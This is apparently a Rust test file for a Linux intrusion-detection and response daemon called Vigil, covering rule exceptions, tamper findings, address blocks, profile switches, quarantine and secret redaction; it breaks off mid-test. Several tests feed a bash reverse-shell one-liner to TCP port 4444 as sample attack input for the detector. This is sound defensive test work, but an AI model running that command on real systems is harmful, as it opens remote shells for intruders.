fn portless(e: &mut Engine) -> usize {
    decisions(e).iter().filter(|r| r["kind"] == "decision" && r.to_string().contains("portless_listener")).count()
}

fn feed(e: &mut Engine, evs: Vec<Event>) {
    for (i, x) in evs.into_iter().enumerate() {
        e.on_event(x, 10 + i as u64);
    }
}

fn first_case(e: &mut Engine) -> u64 {
    let out = e.handle_api(ToCore::Cases, 0);
    out.replies.iter().find_map(|r| if let FromCore::Cases { cases } = r { cases.first().map(|c| c.id) } else { None }).expect("a case")
}

fn exceptions(e: &mut Engine) -> Vec<ExceptionEntry> {
    let out = e.handle_api(ToCore::Exceptions, 0);
    out.replies.into_iter().find_map(|r| if let FromCore::Exceptions { exceptions } = r { Some(exceptions) } else { None }).expect("exception list")
}

fn add_exc(e: &mut Engine, case: Option<u64>, rule: &str, exe: Option<&str>) -> FromCore {
    let out = e.handle_api(ToCore::AddException { case, rule: rule.into(), exe: exe.map(String::from), note: "test".into() }, 0);
    out.replies.into_iter().next().unwrap()
}

#[test]
fn an_exception_from_a_case_silences_that_rule_for_that_program_only() {
    let env = Env::new("exc-case", "", "");
    let mut e = env.engine();
    feed(&mut e, raw_by(60, "/usr/sbin/pktmon", false));
    assert_eq!(portless(&mut e), 1);
    let case = first_case(&mut e);
    assert_eq!(add_exc(&mut e, Some(case), "portless_listener", None), FromCore::Ok);
    let list = exceptions(&mut e);
    assert_eq!(list.len(), 1);
    assert_eq!((list[0].rule.as_str(), list[0].exe.as_str()), ("portless_listener", "/usr/sbin/pktmon"));
    feed(&mut e, raw_by(61, "/usr/sbin/pktmon", false));
    assert_eq!(portless(&mut e), 1, "the excepted program was reported again");
    assert_eq!(exceptions(&mut e)[0].hits, 1);
    feed(&mut e, raw_by(62, "/usr/sbin/other", false));
    assert_eq!(portless(&mut e), 2, "another program must still be reported");
    // A program at the same path in a private mount namespace earns nothing.
    feed(&mut e, raw_by(63, "/usr/sbin/pktmon", true));
    assert_eq!(portless(&mut e), 3, "a foreign image matched the exception");
    // The change is in the decision log.
    assert!(decisions(&mut e).iter().any(|r| r["kind"] == "exception"));
}

#[test]
fn exceptions_survive_a_restart_and_can_be_removed() {
    let env = Env::new("exc-persist", "", "");
    {
        let mut e = env.engine();
        assert_eq!(add_exc(&mut e, None, "portless_listener", Some("/usr/sbin/pktmon")), FromCore::Ok);
    }
    let mut e = env.engine();
    let list = exceptions(&mut e);
    assert_eq!(list.len(), 1);
    feed(&mut e, raw_by(60, "/usr/sbin/pktmon", false));
    assert_eq!(portless(&mut e), 0);
    let out = e.handle_api(ToCore::RemoveException { id: list[0].id }, 0);
    assert_eq!(out.replies[0], FromCore::Ok);
    assert!(exceptions(&mut e).is_empty());
    feed(&mut e, raw_by(61, "/usr/sbin/pktmon", false));
    assert_eq!(portless(&mut e), 1);
}

#[test]
fn too_broad_or_unpinned_exceptions_are_refused() {
    let env = Env::new("exc-refuse", "", "");
    let mut e = env.engine();
    for (rule, exe) in [
        ("portless_listener", "/usr/bin/bash"),
        ("portless_listener", "/usr/bin/python3.12"),
        ("portless_listener", "/usr/bin/env"),
        ("portless_listener", "/home/u/tool"),
        ("portless_listener", "/tmp/x"),
        ("no_such_rule", "/usr/sbin/pktmon"),
        ("portless_listener", "relative/path"),
    ] {
        assert!(matches!(add_exc(&mut e, None, rule, Some(exe)), FromCore::Error { .. }), "{rule} {exe} was accepted");
    }
    assert!(exceptions(&mut e).is_empty());
}

#[test]
fn a_home_program_excepted_from_a_case_is_pinned_to_its_file() {
    let env = Env::new("exc-pin", "", "");
    let mut e = env.engine();
    feed(&mut e, raw_by(60, "/home/u/bin/pktmon", false));
    let case = first_case(&mut e);
    assert_eq!(add_exc(&mut e, Some(case), "portless_listener", None), FromCore::Ok);
    assert!(exceptions(&mut e)[0].file.is_some());
    // Same path, different file (replaced by the user): reported again.
    let mut evs = raw_by(61, "/home/u/bin/pktmon", false);
    if let EventKind::Snapshot(s) = &mut evs[0].kind {
        s.image.file.ino = 77;
    }
    let before = portless(&mut e);
    feed(&mut e, evs);
    assert_eq!(portless(&mut e), before + 1);
}

#[test]
fn the_view_socket_lists_but_never_changes_exceptions() {
    let env = Env::new("exc-view", "", "");
    let mut e = env.engine();
    let out = e.handle_view_api(ToCore::AddException { case: None, rule: "portless_listener".into(), exe: Some("/usr/sbin/pktmon".into()), note: String::new() }, 1000);
    assert!(matches!(out.replies[0], FromCore::Error { .. }));
    let out = e.handle_view_api(ToCore::RemoveException { id: 1 }, 1000);
    assert!(matches!(out.replies[0], FromCore::Error { .. }));
    let out = e.handle_view_api(ToCore::Exceptions, 1000);
    assert!(matches!(out.replies[0], FromCore::Exceptions { .. }));
    let out = e.handle_view_api(ToCore::Actions, 1000);
    assert!(matches!(out.replies[0], FromCore::Actions { .. }));
}

#[test]
fn the_action_list_shows_every_action_with_its_case_and_status() {
    let env = Env::new("actions-list", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let ex = executes(&attack(&mut e, env.service_cg));
    e.on_responder(FromResponder::Done { action_id: ex[0].0.clone(), undo: Some("u1".into()), error: None });
    let out = e.handle_api(ToCore::Actions, 0);
    let FromCore::Actions { actions } = &out.replies[0] else { panic!("{:?}", out.replies) };
    assert_eq!(actions.len(), 2);
    let freeze = actions.iter().find(|a| a.id == ex[0].0).unwrap();
    assert_eq!(freeze.status, "active");
    assert!(freeze.reversible);
    assert!(actions.iter().all(|a| a.case == actions[0].case));
}

#[test]
fn an_attempt_to_kill_vigil_is_reported_but_never_acted_on() {
    let env = Env::new("tamper", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = ev(k(70), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/kill"), argv: vec!["kill".into(), "-9".into(), "500".into()], argv_truncated: false }));
    e.on_event(snap, 1);
    let cmds = e.on_event(ev(k(70), 1, EventKind::Tamper(TamperEvent { op: TamperOp::Signal, target_pid: 500, detail: 9 })), 2);
    assert!(executes(&cmds).is_empty(), "self-protection findings only notify: {cmds:?}");
    let recs = decisions(&mut e);
    let d = recs.iter().find(|r| r["kind"] == "decision").expect("a decision");
    assert!(d.to_string().contains("vigil_tamper"), "{d}");
    assert!(d["summary"]["en"].as_str().unwrap().to_lowercase().contains("vigil"), "{d}");
}

// ---- Address blocks: expiry and the owner's protected list (phase 2D) ----

fn block_remote_env(name: &str, protected_toml: &str) -> Env {
    let env = Env::new(name, "mode = \"enforce\"\n", protected_toml);
    std::fs::create_dir_all(env.etc().join("rules.d")).unwrap();
    std::fs::write(
        env.etc().join("rules.d/50-block.toml"),
        "[[rule]]\nid = \"t_block\"\ntitle = \"t\"\ntitle_tr = \"t\"\non = \"connect\"\nseverity = \"high\"\nwhen = 'shell and remote.public'\nrespond = [\"block_remote\"]\n",
    )
    .unwrap();
    env
}

fn connect_to(e: &mut Engine, addr: &str) -> Vec<ToResponder> {
    let snap = ev(k(30), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/bash"), argv: vec!["bash".into()], argv_truncated: false }));
    e.on_event(snap, 1);
    let a: std::net::IpAddr = addr.parse().unwrap();
    let n = NetEvent { family: Family::Inet, addr: a, port: 4444, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false, suppressed: 0, rate_limited: false };
    e.on_event(ev(k(30), 1, EventKind::Connect(n)), 2)
}

#[test]
fn address_blocks_carry_an_expiry() {
    let env = block_remote_env("ttl", "");
    let mut e = env.engine();
    let cmds = connect_to(&mut e, "198.51.100.7");
    let exp = cmds.iter().find_map(|c| match c {
        ToResponder::Execute { action: Action::BlockAddr { .. }, expires_in_secs, .. } => Some(*expires_in_secs),
        _ => None,
    });
    assert_eq!(exp, Some(Some(3600)), "{cmds:?}");
}

#[test]
fn the_owners_protected_addresses_are_never_blocked() {
    let env = block_remote_env("protaddr", "addrs = [\"198.51.100.0/24\"]\n");
    let mut e = env.engine();
    let cmds = connect_to(&mut e, "198.51.100.7");
    assert!(!cmds.iter().any(|c| matches!(c, ToResponder::Execute { action: Action::BlockAddr { .. }, .. })), "{cmds:?}");
    let recs = decisions(&mut e);
    assert!(recs.iter().any(|r| r.to_string().contains("not_protected")), "the refusal is logged");
}

#[test]
fn a_bad_protected_address_is_a_config_error() {
    let env = Env::new("badaddr", "", "addrs = [\"300.1.1.1\"]\n");
    assert!(Config::load(&env.etc()).is_err());
}

// ---- Review fixes (night 2026-12-10) -------------------------------------

fn hits_on_disk(env: &Env) -> u64 {
    let v: serde_json::Value = serde_json::from_slice(&std::fs::read(env.root.join("state/exceptions.json")).unwrap()).unwrap();
    v[0]["hits"].as_u64().unwrap()
}

#[test]
fn exception_hits_are_counted_in_memory_and_flushed_later() {
    // Review I2: a save with fsync per covered finding let any user slow core down.
    let env = Env::new("exc-flush", "", "");
    let mut e = env.engine();
    assert_eq!(add_exc(&mut e, None, "portless_listener", Some("/usr/sbin/pktmon")), FromCore::Ok);
    feed(&mut e, raw_by(60, "/usr/sbin/pktmon", false));
    feed(&mut e, raw_by(61, "/usr/sbin/pktmon", false));
    assert_eq!(exceptions(&mut e)[0].hits, 2);
    assert_eq!(hits_on_disk(&env), 0, "not written per hit");
    e.flush_state();
    assert_eq!(hits_on_disk(&env), 2);
}

#[test]
fn rewriting_a_pinned_program_in_place_ends_its_exception() {
    // Review I3: `cp evil ~/bin/tool` keeps the inode and generation; the
    // change time moves.
    let env = Env::new("exc-ctime", "", "");
    let mut e = env.engine();
    feed(&mut e, raw_by(60, "/home/u/bin/pktmon", false));
    let case = first_case(&mut e);
    assert_eq!(add_exc(&mut e, Some(case), "portless_listener", None), FromCore::Ok);
    let before = portless(&mut e);
    let mut evs = raw_by(61, "/home/u/bin/pktmon", false);
    if let EventKind::Snapshot(s) = &mut evs[0].kind {
        s.image.file.ctime_sec = 99;
    }
    feed(&mut e, evs);
    assert_eq!(portless(&mut e), before + 1, "the rewritten file kept the exception");
}

#[test]
fn a_case_exception_must_name_the_program_when_the_rule_has_several() {
    // Review I4: core took the first subject of the rule; an attacker's
    // program could be excepted instead of the one the owner meant.
    let env = Env::new("exc-pick", "", "");
    let mut e = env.engine();
    let snap = |pid: u32, parent: u32, path: &str| ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    let raw = |pid: u32| ev(k(pid), 1, EventKind::RawSocket(RawSocketEvent { socket_family: 17, sock_type: 2, protocol: 0 }));
    let mut b = image("/usr/sbin/legit");
    b.file.ino = 10;
    e.on_event(snap(70, 1, "/usr/sbin/evil"), 1);
    e.on_event(raw(70), 2);
    e.on_event(ev(k(71), 1, EventKind::Snapshot(SnapshotEvent { parent: k(70), image: b, argv: vec!["legit".into()], argv_truncated: false })), 3);
    e.on_event(raw(71), 4);
    let case = first_case(&mut e);
    let subjects = e.handle_api(ToCore::Case { id: case }, 0);
    let FromCore::Case { case: c } = &subjects.replies[0] else { panic!() };
    assert_eq!(c["findings"].as_array().unwrap().len(), 2, "both programs belong to one case: {c}");
    assert!(matches!(add_exc(&mut e, Some(case), "portless_listener", None), FromCore::Error { .. }), "ambiguous add accepted");
    assert_eq!(add_exc(&mut e, Some(case), "portless_listener", Some("/usr/sbin/legit")), FromCore::Ok);
    assert_eq!(exceptions(&mut e)[0].exe, "/usr/sbin/legit");
}

#[test]
fn a_case_from_before_a_restart_still_opens_and_takes_an_exception() {
    // Host, 2026-12-18: `vigil report` prints commands with case ids; after
    // a core restart they answered "no case 1087".
    let env = Env::new("exc-restart", "", "");
    let raw = |pid: u32| ev(k(pid), 1, EventKind::RawSocket(RawSocketEvent { socket_family: 17, sock_type: 2, protocol: 0 }));
    let snap = |pid: u32, img: Image| ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: img, argv: vec!["x".into()], argv_truncated: false }));
    let case = {
        let mut e = env.engine();
        // In a home directory: only the case knows the file to pin.
        e.on_event(snap(70, image("/home/u/.local/bin/tool")), 1);
        e.on_event(raw(70), 2);
        first_case(&mut e)
    };
    let mut e = env.engine();
    let FromCore::Case { case: c } = &e.handle_api(ToCore::Case { id: case }, 0).replies[0] else { panic!("the case is gone") };
    assert_eq!(c["findings"][0]["rule_id"], "portless_listener");
    assert_eq!(c["closed"], true);
    assert!(matches!(&e.handle_view_api(ToCore::Case { id: case }, 1000).replies[0], FromCore::Error { .. }), "a viewer must not make core scan its log");
    assert_eq!(add_exc(&mut e, Some(case), "portless_listener", None), FromCore::Ok);
    let x = &exceptions(&mut e)[0];
    assert_eq!(x.exe, "/home/u/.local/bin/tool");
    assert!(x.file.is_some() && x.ctime.is_some(), "pinned to the file of the case");
    assert!(matches!(add_exc(&mut e, Some(case), "server_spawns_shell", None), FromCore::Error { .. }), "the rule did not fire in that case");
    assert!(matches!(&e.handle_api(ToCore::Case { id: 9999 }, 0).replies[0], FromCore::Error { .. }));
}

#[test]
fn launchers_and_paths_others_can_write_are_refused_by_path() {
    // Review I6.
    let env = Env::new("exc-i6", "", "");
    let mut e = env.engine();
    let tmpdir = env.root.join("opt-tool");
    std::fs::create_dir_all(&tmpdir).unwrap();
    let mine = tmpdir.join("tool");
    std::fs::write(&mine, "x").unwrap();
    for exe in ["/usr/bin/awk", "/usr/bin/gawk", "/usr/bin/find", "/usr/bin/gdb", "/usr/bin/ssh", "/usr/bin/vim", "/usr/bin/make", "/usr/bin/tmux", "/lib/ld-musl-x86_64.so.1", "/run/media/u/stick/tool", "/mnt/x/tool", mine.to_str().unwrap()] {
        assert!(matches!(add_exc(&mut e, None, "portless_listener", Some(exe)), FromCore::Error { .. }), "{exe} accepted");
    }
    assert_eq!(add_exc(&mut e, None, "portless_listener", Some("/usr/sbin/pktmon")), FromCore::Ok, "root-owned directories stay addable");
}

#[test]
fn repeated_tamper_findings_alone_do_not_make_a_case_critical() {
    // Review M6: `sudo pkill vigil` hits three daemons; the owner's own
    // command must not be labelled malicious.
    let env = Env::new("tamper-pkill", "", "");
    let mut e = env.engine();
    let snap = ev(k(70), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/usr/bin/pkill"), argv: vec!["pkill".into()], argv_truncated: false }));
    e.on_event(snap, 1);
    for (i, target) in [500u32, 501, 502].into_iter().enumerate() {
        e.on_event(ev(k(70), 1, EventKind::Tamper(TamperEvent { op: TamperOp::Signal, target_pid: target, detail: 15 })), 2 + i as u64);
    }
    let out = e.handle_api(ToCore::Cases, 0);
    let FromCore::Cases { cases } = &out.replies[0] else { panic!() };
    assert!(cases.iter().all(|c| c.severity != "critical"), "{cases:?}");
}

#[test]
fn a_corrupt_exception_file_is_set_aside_with_an_alarm() {
    // Review M7: a corrupt file stopped core, so all of Vigil stayed off.
    let env = Env::new("exc-corrupt", "", "");
    std::fs::create_dir_all(env.root.join("state")).unwrap();
    std::fs::write(env.root.join("state/exceptions.json"), "{not json").unwrap();
    let mut e = env.engine();
    assert!(exceptions(&mut e).is_empty());
    assert!(env.root.join("state/exceptions.json.corrupt").exists());
    assert!(decisions(&mut e).iter().any(|r| r["kind"] == "alarm" && r.to_string().contains("exceptions")), "no alarm");
}

#[test]
fn covered_findings_leave_a_rate_limited_trace_in_the_log() {
    // Review M8: an abused exception must be visible in the decision log.
    let env = Env::new("exc-trace", "", "");
    let mut e = env.engine();
    assert_eq!(add_exc(&mut e, None, "portless_listener", Some("/usr/sbin/pktmon")), FromCore::Ok);
    for pid in 60..65 {
        feed(&mut e, raw_by(pid, "/usr/sbin/pktmon", false));
    }
    let n = decisions(&mut e).iter().filter(|r| r["kind"] == "exception" && r["op"] == "suppressed").count();
    assert_eq!(n, 1, "one trace per exception per window");
}

// ---- Runtime profile switch ----------------------------------------------

fn profile_of(e: &mut Engine) -> String {
    let out = e.handle_api(ToCore::Status, 0);
    let FromCore::Status { status } = &out.replies[0] else { panic!() };
    status.profile.clone()
}

#[test]
fn the_profile_switches_at_runtime_survives_a_restart_and_is_logged() {
    let env = Env::new("profile", "", "");
    {
        let mut e = env.engine();
        assert_eq!(profile_of(&mut e), "server");
        let out = e.handle_api(ToCore::SetProfile { profile: "desktop".into() }, 0);
        assert_eq!(out.replies[0], FromCore::Ok);
        assert_eq!(profile_of(&mut e), "desktop");
        assert!(decisions(&mut e).iter().any(|r| r["kind"] == "profile_change" && r["to"] == "desktop"));
        let n = decisions(&mut e).len();
        assert_eq!(e.handle_api(ToCore::SetProfile { profile: "desktop".into() }, 0).replies[0], FromCore::Ok);
        assert_eq!(decisions(&mut e).len(), n, "setting the current profile logs nothing");
        let bad = e.handle_api(ToCore::SetProfile { profile: "laptop".into() }, 0);
        assert!(matches!(bad.replies[0], FromCore::Error { .. }));
    }
    let mut e = env.engine();
    assert_eq!(profile_of(&mut e), "desktop", "persisted");
    let view = e.handle_view_api(ToCore::SetProfile { profile: "server".into() }, 1000);
    assert!(matches!(view.replies[0], FromCore::Error { .. }), "read-only socket");
}

#[test]
fn rules_follow_the_switched_profile() {
    // temp_binary_connects_out: freeze on servers, notify on desktops.
    let env = Env::new("profile-rules", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    e.handle_api(ToCore::SetProfile { profile: "desktop".into() }, 0);
    let snap = ev(k(40), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/tmp/x"), argv: vec!["x".into()], argv_truncated: false }));
    e.on_event(snap, 1);
    let n = NetEvent { family: Family::Inet, addr: "198.51.100.7".parse().unwrap(), port: 443, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false, suppressed: 0, rate_limited: false };
    let cmds = e.on_event(ev(k(40), 1, EventKind::Connect(n)), 2);
    assert!(executes(&cmds).is_empty(), "desktop rules apply after the switch (notify only): {cmds:?}");
    assert!(decisions(&mut e).iter().any(|r| r.to_string().contains("temp_binary_connects_out")), "still reported");
}

#[test]
fn a_server_running_many_techniques_is_contained_every_time() {
    // VM test 87 (Atomic Red Team subset): twelve children of one server.
    let env = Env::new("art-source", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, parent: u32, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
    e.on_event(snap(10, 1, "/usr/sbin/nginx", env.service_cg), 2);
    let mut frozen = 0;
    for i in 0..12u32 {
        let pid = 100 + i;
        e.on_event(ev(k(10), env.service_cg, EventKind::Fork(ForkEvent { child: k(pid), shares: false })), 3 + u64::from(i) * 10);
        let cmds = e.on_event(
            ev(k(pid), env.service_cg, EventKind::Exec(ExecEvent {
                filename: "/bin/bash".into(),
                image: image("/usr/bin/bash"),
                interpreter: None,
                argv: vec!["bash".into(), "-c".into(), format!("bash -i >& /dev/tcp/1.2.3.{i}/4444 0>&1")],
                argv_truncated: false,
                parent: k(10),
                verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
            4 + u64::from(i) * 10,
        );
        if executes(&cmds).iter().any(|(_, _, a)| matches!(a, Action::FreezeProcess { .. })) {
            frozen += 1;
        }
    }
    assert_eq!(frozen, 12, "every technique from the one server is frozen");
}

#[test]
fn a_server_payload_in_tmp_is_quarantined_by_path() {
    // Phase 2G: exec_from_tmp_by_service also quarantines the file on servers.
    let env = Env::new("quarantine", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, parent: u32, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
    e.on_event(snap(10, 1, "/usr/sbin/nginx", env.service_cg), 2);
    e.on_event(ev(k(10), env.service_cg, EventKind::Fork(ForkEvent { child: k(11), shares: false })), 3);
    let mut img = image("/tmp/payload");
    img.file.ino = 4242;
    let cmds = e.on_event(
        ev(k(11), env.service_cg, EventKind::Exec(ExecEvent {
            filename: "/tmp/payload".into(),
            image: img,
            interpreter: None,
            argv: vec!["/tmp/payload".into()],
            argv_truncated: false,
            parent: k(10),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
        4,
    );
    let q = executes(&cmds).into_iter().find_map(|(_, _, a)| if let Action::QuarantineFile { file, path, .. } = a { Some((file.ino, path)) } else { None });
    assert_eq!(q, Some((4242, "/tmp/payload".to_string())), "{cmds:?}");
}

#[test]
fn daemonized_children_of_one_service_stay_one_source() {
    // Review I3: a double fork leaves the process tree but never the
    // service's cgroup; the rate limit's source is the unit.
    let env = Env::new("art-unit", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, parent: u32, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
    let mut frozen = 0;
    for i in 0..14u32 {
        // Each reverse shell is a child of PID 1 (daemonized), inside web.service.
        let pid = 300 + i;
        e.on_event(snap(pid, 1, "/usr/bin/bash", env.service_cg), 2 + u64::from(i) * 10);
        let cmds = e.on_event(
            ev(k(pid), env.service_cg, EventKind::Exec(ExecEvent {
                filename: "/bin/bash".into(),
                image: image("/usr/bin/bash"),
                interpreter: None,
                argv: vec!["bash".into(), "-c".into(), format!("bash -i >& /dev/tcp/1.2.3.{i}/4444 0>&1")],
                argv_truncated: false,
                parent: k(1),
                verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
            3 + u64::from(i) * 10,
        );
        if executes(&cmds).iter().any(|(_, _, a)| matches!(a, Action::FreezeProcess { .. })) {
            frozen += 1;
        }
    }
    assert_eq!(frozen, 14, "all daemonized shells of one service are contained");
}

#[test]
fn held_actions_raise_an_alarm() {
    // Audit 2026-12-11 I-1: hitting a rate limit must be loud, never a
    // silent stop.
    let env = Env::new("art-alarm", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let snap = |pid: u32, parent: u32, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
    for i in 0..34u32 {
        let pid = 400 + i;
        e.on_event(snap(pid, 1, "/usr/bin/bash", env.service_cg), 2 + u64::from(i) * 10);
        e.on_event(
            ev(k(pid), env.service_cg, EventKind::Exec(ExecEvent {
                filename: "/bin/bash".into(),
                image: image("/usr/bin/bash"),
                interpreter: None,
                argv: vec!["bash".into(), "-c".into(), format!("bash -i >& /dev/tcp/1.2.3.{i}/4444 0>&1")],
                argv_truncated: false,
                parent: k(1),
                verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
            3 + u64::from(i) * 10,
        );
    }
    let alarms: Vec<serde_json::Value> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "alarm").collect();
    assert!(alarms.iter().any(|a| a["alarm"] == "rate_limit"), "{alarms:?}");
}

#[test]
fn the_view_socket_shows_command_lines_without_secrets() {
    // Audit 2026-12-11 M-2: vigil-view members saw root's `mysql -p...`.
    let env = Env::new("view-redact", "", "");
    let mut e = env.engine();
    e.on_event(
        ev(k(500), env.service_cg, EventKind::Exec(ExecEvent {
            filename: "/usr/bin/mysql".into(),
            image: image("/usr/bin/mysql"),
            interpreter: None,
            argv: vec!["mysql".into(), "-uroot".into(), "-phunter2".into()],
            argv_truncated: false,
            parent: k(1),
            verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
        5,
    );
    let shown = |out: vigil_core::engine::ApiOutcome| serde_json::to_string(&out.replies).unwrap();
    let view = shown(e.handle_view_api(ToCore::Events { limit: 10, follow: false }, 1000));
    assert!(view.contains("mysql") && !view.contains("hunter2"), "{view}");
    let admin = shown(e.handle_api(ToCore::Events { limit: 10, follow: false }, 0));
    assert!(admin.contains("hunter2"), "root sees the raw event");
}

#[test]
fn a_huge_decision_request_is_bounded() {
    // Audit 2026-12-11 I-2: limit u64::MAX parsed the whole log on core's loop.
    assert_eq!(vigil_core::engine::reply_limit(usize::MAX), vigil_core::engine::MAX_DECISIONS_REPLY);
    assert_eq!(vigil_core::engine::reply_limit(20), 20);
}

#[test]
fn a_follower_that_does_not_read_is_dropped() {
    // Audit 2026-12-11 I-2: a view client that never read grew an
    // unbounded queue in core.
    use vigil_core::daemon::{Follower, FOLLOW_QUEUE};
    let (f, rx) = Follower::new(true);
    for _ in 0..FOLLOW_QUEUE {
        assert!(f.offer(FromCore::Ok));
    }
    assert!(!f.offer(FromCore::Ok), "the queue is full: drop the follower");
    drop(rx);
    let (f, rx) = Follower::new(false);
    for _ in 0..FOLLOW_QUEUE * 2 {
        assert!(f.offer(FromCore::Ok));
        let _ = rx.recv().unwrap();
        f.delivered();
    }
}

#[test]
fn a_database_port_is_never_denied_to_bind() {
    // Audit 2026-12-11 I-4: a user squatting 5432 before postgres started
    // made Vigil deny the port to everyone, postgres included. The
    // squatter is still frozen.
    let env = Env::new("dbsquat", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    e.on_event(ev(k(70), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image("/dev/shm/x"), argv: vec!["x".into()], argv_truncated: false })), 1);
    let net = |port| NetEvent { family: Family::Inet, addr: "0.0.0.0".parse().unwrap(), port, proto: Proto::Tcp, verdict: Verdict::Allowed, other_net_ns: false, suppressed: 0, rate_limited: false };
    let cmds = e.on_event(ev(k(70), 1, EventKind::Bind(net(5432))), 2);
    let acts = executes(&cmds);
    assert!(!acts.iter().any(|(_, _, a)| matches!(a, Action::DenyBind { .. })), "{acts:?}");
    assert!(acts.iter().any(|(_, _, a)| matches!(a, Action::FreezeProcess { .. })), "{acts:?}");
    let cmds = e.on_event(ev(k(70), 1, EventKind::Bind(net(4444))), 3);
    assert!(executes(&cmds).iter().any(|(_, _, a)| matches!(a, Action::DenyBind { port: 4444, .. })), "other ports are still denied");
}

#[test]
fn a_one_shot_request_ends_with_the_connection_closed() {
    // The audit I-2 follower kept a sender alive in the client thread: the
    // connection never closed after the replies, so `vigil status` (and
    // install.sh, which waits on it) hung forever.
    use std::io::BufReader;
    use std::sync::atomic::AtomicBool;
    use std::sync::Arc;
    let env = Env::new("oneshot", "", "");
    let mut cfg = Config::load(&env.etc()).unwrap();
    cfg.api_socket = env.root.join("core.sock");
    cfg.view_socket = env.root.join("view.sock");
    cfg.sensor_socket = env.root.join("no-sensor.sock");
    cfg.responder_socket = env.root.join("no-responder.sock");
    let stop = Arc::new(AtomicBool::new(false));
    let s2 = stop.clone();
    let daemon = std::thread::spawn(move || vigil_core::daemon::run(cfg, s2));
    let sock = env.root.join("view.sock");
    let t0 = std::time::Instant::now();
    let s = loop {
        match std::os::unix::net::UnixStream::connect(&sock) {
            Ok(s) => break s,
            Err(_) if t0.elapsed() < std::time::Duration::from_secs(5) => std::thread::sleep(std::time::Duration::from_millis(20)),
            Err(e) => panic!("core did not listen: {e}"),
        }
    };
    s.set_read_timeout(Some(std::time::Duration::from_secs(3))).unwrap();
    let mut w = s.try_clone().unwrap();
    write_msg(&mut w, &ToCore::Status).unwrap();
    let mut r = BufReader::new(s);
    let mut replies = 0;
    loop {
        match read_msg::<_, FromCore>(&mut r) {
            Ok(Some(_)) => replies += 1,
            Ok(None) => break,
            Err(e) => panic!("no end of stream after {replies} replies: {e}"),
        }
    }
    assert_eq!(replies, 1);
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    daemon.join().unwrap().unwrap();
}

/// Old records come from the files, new ones from the engine; a follower
/// gets both, in order and none twice.
#[test]
fn old_and_new_records_follow_each_other() {
    use std::io::BufReader;
    use std::os::unix::net::UnixStream;
    use std::sync::atomic::AtomicBool;
    use std::sync::Arc;
    let env = Env::new("history", "", "");
    let mut cfg = Config::load(&env.etc()).unwrap();
    cfg.api_socket = env.root.join("core.sock");
    cfg.view_socket = env.root.join("view.sock");
    cfg.sensor_socket = env.root.join("sensor.sock");
    cfg.responder_socket = env.root.join("no-responder.sock");
    let sensor = std::os::unix::net::UnixListener::bind(&cfg.sensor_socket).unwrap();
    let mut old = vigil_store::decision::DecisionLog::open(&cfg.state_dir.join("decisions"), 2000).unwrap();
    for i in 0..20 {
        old.append(vigil_store::decision::DecisionRecord {
            kind: vigil_store::decision::RecordKind::Alarm,
            time: "2026-12-07T00:00:00Z".into(),
            boot_ns: i,
            host: "h".into(),
            mode: Mode::Shadow,
            profile: "desktop".into(),
            case_id: None,
            summary: vigil_store::summary::Summary { en: "e".into(), tr: "t".into() },
            body: serde_json::json!({ "alarm": "x" }),
        })
        .unwrap();
    }
    drop(old);
    let stop = Arc::new(AtomicBool::new(false));
    let s2 = stop.clone();
    let view = cfg.view_socket.clone();
    let daemon = std::thread::spawn(move || vigil_core::daemon::run(cfg, s2));
    let t0 = std::time::Instant::now();
    let ask = |path: &std::path::Path, req: &ToCore| loop {
        match UnixStream::connect(path) {
            Ok(mut s) => {
                s.set_read_timeout(Some(std::time::Duration::from_secs(5))).unwrap();
                write_msg(&mut s, req).unwrap();
                return BufReader::new(s);
            }
            Err(_) if t0.elapsed().as_secs() < 5 => std::thread::sleep(std::time::Duration::from_millis(20)),
            Err(e) => panic!("core did not listen: {e}"),
        }
    };
    let seq = |r: &mut BufReader<UnixStream>| match read_msg::<_, FromCore>(r) {
        Ok(Some(FromCore::Decision { record })) => record["seq"].as_u64(),
        Ok(None) => None,
        other => panic!("{other:?}"),
    };
    let mut r = ask(&view, &ToCore::Decisions { limit: 5, follow: false });
    let got: Vec<u64> = std::iter::from_fn(|| seq(&mut r)).collect();
